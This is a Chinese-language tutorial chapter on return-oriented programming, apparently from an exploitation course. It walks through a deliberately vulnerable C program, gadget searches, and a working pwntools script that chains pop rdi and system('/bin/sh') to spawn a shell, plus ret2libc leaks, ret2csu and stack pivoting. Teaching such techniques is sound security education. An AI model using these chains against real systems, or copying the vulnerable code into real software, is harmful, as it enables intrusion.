ROP 返回导向编程
========================================

本节导学
----------------------------------------
- 学完能做到：NX 开着、栈不能执行时，不再写 shellcode，而是从程序与 libc 里搜出 ``pop rdi; ret`` 这类片段，把栈上的地址串排成一条链，最终调用 ``system("/bin/sh")``。
- 前置知识：``stack`` 一节求 OFFSET 的方法、x86-64 调用约定、``.plt`` 与 ``.got`` 的作用（见 basic/code/asm）。
- 真实工作中的位置：现代程序默认 NX，纯栈溢出几乎都演化成 ROP。它是"控制流复用"这一思想的第一个落地形态，后面 ret2csu、SROP、栈迁移都是它的补充。

原理
----------------------------------------
NX 让栈不可执行，但程序里本来就有一大堆以 ``ret`` 结尾的小片段，每条片段做一两件事，比如 ``pop rdi; ret``。既然不能注入新指令，那就把"已有的指令"按想要的顺序串起来：``ret`` 天生就会从栈上取下一个地址跳过去，于是栈上排的地址串就是一段程序。

类比：像用乐高拼句子。你不能自己生产塑料（不能注入代码），但盒子里每一块都写着"做一件事然后交给下一块"。你只要按顺序摆好零件，成品就是你要的句子。

因果链：
1. ``ret`` 的语义是"读栈顶、跳到那里"，天然等价于一条可控的跳转指令。
2. 于是栈上每一格 8 字节都是一个"下一站"，把格子里填上 gadget 地址就恢复了执行能力。
3. gadget 之间靠寄存器传值，所以要先用 ``pop`` 类 gadget 把参数装进 ``rdi``、``rsi``、``rdx``。
4. 当程序里找不到需要的 ``pop`` 时，才需要 ret2csu 或栈迁移这类变通——它们不是新原理，而是补 gadget 缺口。

分类与判断
----------------------------------------
按链的目标分（决定你搜什么）：
- ret2plt：跳到程序自带的 ``system@plt``，判据是 ``objdump -d`` 里能看到 ``<system@plt>`` 且程序里有 ``/bin/sh`` 字符串。
- ret2libc：先泄露 libc 函数真实地址、算出基址，再跳到 libc 里的 ``system``，判据是有可用的输出函数（``puts``、``write``）和一个可重复触发的漏洞点。
- one_gadget：直接跳到 libc 里"一句就能拿 shell"的位置，判据是寄存器与栈满足约束（可用 one_gadget 工具检查）。
- SROP：能触发 ``sigreturn`` 时一次恢复全部寄存器，判据是有 ``syscall`` gadget 且 ``rax`` 可控为 15。

按 gadget 来源分：程序自身（地址固定，无 PIE 时最省事）、libc（需先泄露基址，但 gadget 齐全）、``vsyscall``\ （固定地址，只能做极少数事）。判据是保护组合：无 PIE 先在程序内找，有 PIE 就必须先泄露。

按可控空间分：栈上空间足够时放整条链；只够覆盖返回地址时改用栈迁移把栈搬到可控的堆或 bss。

前置知识速查
----------------------------------------
1. 调用约定：第一个参数在 ``rdi``，第二个在 ``rsi``，第三个在 ``rdx``；调用前 ``rsp`` 需 16 字节对齐。
2. ``.plt`` 与 ``.got``：``system@plt`` 是一段固定的跳板，``system@got`` 存真实地址；泄露打 got，调用打 plt。
3. gadget 读法：``pop rdi; ret`` 表示"从栈上取 8 字节放进 rdi，然后跳到下一个栈元素"。
4. 拼接工具：``p64(addr)`` 逐个拼，或 ``flat([a, b, c])`` 一次拼，地址自动补 8 字节。
5. 对齐规则：进函数时 ``rsp % 16 == 8``（因为 ``call`` 压了返回地址），不满足就多塞一个 ``ret``。

环境准备
----------------------------------------
把 ``stack`` 一节的后门函数删掉，只留溢出点，逼自己造链：

::

    #include <stdio.h>
    #include <stdlib.h>
    #include <unistd.h>

    int main(void) {
        char buf[64];
        write(1, "name: ", 6);
        read(0, buf, 0x200);
        return 0;
    }

编译并确认保护，同时准备好搜索工具：

::

    gcc -fno-stack-protector -no-pie -o BINARY vuln.c
    checksec --file=BINARY
    pip3 install ROPGadget ropper pwntools

应看到：``No canary found``、``NX enabled``、``No PIE``。判读：NX 开着所以不能写 shellcode；无 PIE 所以 gadget 地址固定，可以直接写进 payload。

分步实操
----------------------------------------
Step 1：先求 OFFSET，再谈链
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
任何 ROP 的第一步都是偏移，方法与 ``stack`` 一节完全相同：

::

    cyclic 200 > pattern.txt
    gdb -q BINARY -ex "run < pattern.txt" -ex "info registers rip"
    cyclic -l 0x6161616c6161616b

应看到 ``72``\ （即 0x48）。判读：偏移不对，后面所有地址都会错位 8 字节，表现为"跳到了一个合法但无关的地址"。先把 OFFSET 钉死再往下做。

Step 2：搜出需要的 gadget
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
调用 ``system`` 只需要一个干净的 ``pop rdi; ret``：

::

    ROPgadget --binary BINARY --only "pop|ret" | grep "pop rdi"
    ropper --file BINARY --search "pop rdi; ret"
    ROPgadget --binary BINARY | grep ": ret$"

应看到类似 ``0x0000000000401234 : pop rdi ; ret`` 一行，以及若干单独的 ``ret``。
判读：优先选"只做一件事"的 gadget。带 ``add rsp, 8`` 之类副作用的会多吃一个栈元素，链里必须补 8 字节占位；``pop rdi; pop rbp; ret`` 则要多填一个值。

Step 3：确定参数地址
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
``system`` 需要 ``rdi`` 指向 ``"/bin/sh"``。两条路：程序里本来就有这个字符串，或者自己写进可写段：

::

    ROPgadget --binary BINARY --string "/bin/sh"
    readelf -SW BINARY | grep -E "\.bss|\.data"

应看到：要么直接给出字符串地址，要么给出 ``.bss`` 的起始地址（如 ``0x404040``）。
判读：没有现成字符串时，先用 ``read`` 把 ``/bin/sh`` 读到 ``.bss``，再拿这个地址当参数——多一段链，但完全可行。

Step 4：拼出第一条链
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
按"填满 → pop rdi → 参数 → 对齐 ret → system"的顺序摆：

::

    from pwn import *

    context(arch="amd64", os="linux", log_level="debug")
    elf = ELF("BINARY")

    OFFSET   = 0x48
    pop_rdi  = 0x401234                 # Step 2 搜到的地址
    ret      = 0x40101a                 # 单独一条 ret，用于栈对齐
    binsh    = 0x402008                 # Step 3 得到的字符串地址
    system   = elf.plt["system"]

    payload  = b"A" * OFFSET
    payload += p64(pop_rdi) + p64(binsh)
    payload += p64(ret)                 # 对齐：进 system 前 rsp % 16 == 8
    payload += p64(system)

    io = process("BINARY")
    io.send(payload)
    io.interactive()

应看到：脚本一发送就进入交互 shell。判读：如果崩在 ``movaps``，就是对齐问题，删掉或加上那条 ``ret``；如果崩在 ``system`` 内部但没 shell，多半是 ``binsh`` 地址写错，用 ``x/s 0x402008`` 验证。

Step 5：先泄露再打第二遍
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
ret2libc 是"同一漏洞用两遍"：第一遍泄露，第二遍利用。

::

    payload  = b"A" * OFFSET
    payload += p64(pop_rdi) + p64(elf.got["puts"])
    payload += p64(elf.plt["puts"])     # 打印 puts 的真实地址
    payload += p64(elf.symbols["main"]) # 回到 main，再来一次

应看到：程序回显 6 字节的地址（``puts`` 的真实地址），随后重新打印 ``name: ``。
判读：从泄露值减去 libc 里 ``puts`` 的偏移得到基址；泄露值只有 6 字节有效，要用 ``u64(data.ljust(8, b"\x00"))`` 补零。基址算出来后，第二段链直接把 ``system`` 与 ``/bin/sh`` 换成 libc 内的真实地址。

Step 6：gadget 不够时的两条退路
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
ret2csu（借 ``__libc_csu_init`` 里的两段代码设置三个寄存器）：

::

    0x4011a0 : pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
    0x401186 : mov rdx, r14 ; mov rsi, r13 ; mov edi, r12d ; call qword [r15+rbx*8]

应看到：第一段能一次装好 ``rdi``/``rsi``/``rdx`` 的来源寄存器，第二段完成调用。
判读：这是"没有 ``pop rdx`` 时"的标准替代方案；链里要注意 ``rbx`` 与 ``rbp`` 的组合（常用 0 与 1）避免循环。

栈迁移（可控空间不够放整条链时）：

::

    leave ; ret    等价于    mov rsp, rbp ; pop rbp ; ret

应看到：``rsp`` 被改成 ``rbp`` 的值，随后从新栈上继续取地址。判据是你能控制 ``rbp``（用 ``pop rbp; ret``）且有一块更大的可写缓冲区（bss 或堆）。迁移成功后，整条链要重新铺在新地址上。

验证与判读
----------------------------------------
成功的最小证据链：``ROPgadget`` 能搜到所用 gadget → 断点停在 ``pop rdi`` 时 ``rdi`` 等于参数地址 → 断点停在 ``system`` 时 ``rdi`` 指向 ``/bin/sh``、``rsp`` 对齐 → 拿到 shell 后 ``id`` 有回显。失败时先查三件事：OFFSET 是否 8 字节对齐错位、PIE 是否其实开着（地址每次变）、链里是否漏了某个 gadget 的副作用占位。

常见坑
----------------------------------------
- 忘对齐：``movaps`` 崩溃是典型症状，加一条 ``ret`` 就好。
- 用了带副作用的 gadget：``pop rdi; pop rbp; ret`` 只填一个值，后续整条链错位。
- 泄露地址没补零：只读到 6 字节就 ``u64``，得到巨大或错误的基址。
- 链尾没有"停住"的地址：函数返回后继续从栈上取地址，容易跳到非法位置，末尾放个 ``exit`` 或死循环地址更稳。
- 在 PIE 程序里用固定地址：本地跑通纯属运气（基址恰好一致），远程必挂。

练习
----------------------------------------
1. 在同一个 BINARY 里搜出所有 ``pop rsi`` 与 ``pop rdx``，说明为什么后三个参数比第一个难搞。
2. 把 Step 4 的链改成调用 ``execve("/bin/sh", 0, 0)``，需要哪几个 gadget？
3. 用 ret2csu 调一次 ``write(1, got["read"], 8)``，把泄露值打印出来。
4. 写一个两段式 ret2libc 脚本，把 libc 基址、system 地址、``/bin/sh`` 地址都打印出来核对。
5. 组合题：漏洞只给 24 字节可控空间，用 ``leave; ret`` 把栈迁到 bss，再在新栈上跑完整链。

小结
----------------------------------------
原理是"``ret`` 就是可控跳转、已有代码可以复用"，判据是"搜得到干净 gadget、断点处寄存器等于预期值"，动作是"求 OFFSET → 搜 gadget → 定参数地址 → 拼链 → 处理对齐与副作用"。

参考链接
----------------------------------------
- `ROPgadget <https://github.com/JonathanSalwan/ROPgadget>`_
- `ropper <https://github.com/sashs/Ropper>`_
- `ROP Emporium <https://ropemporium.com/>`_
- `pwntools 文档 <https://docs.pwntools.com/>`_
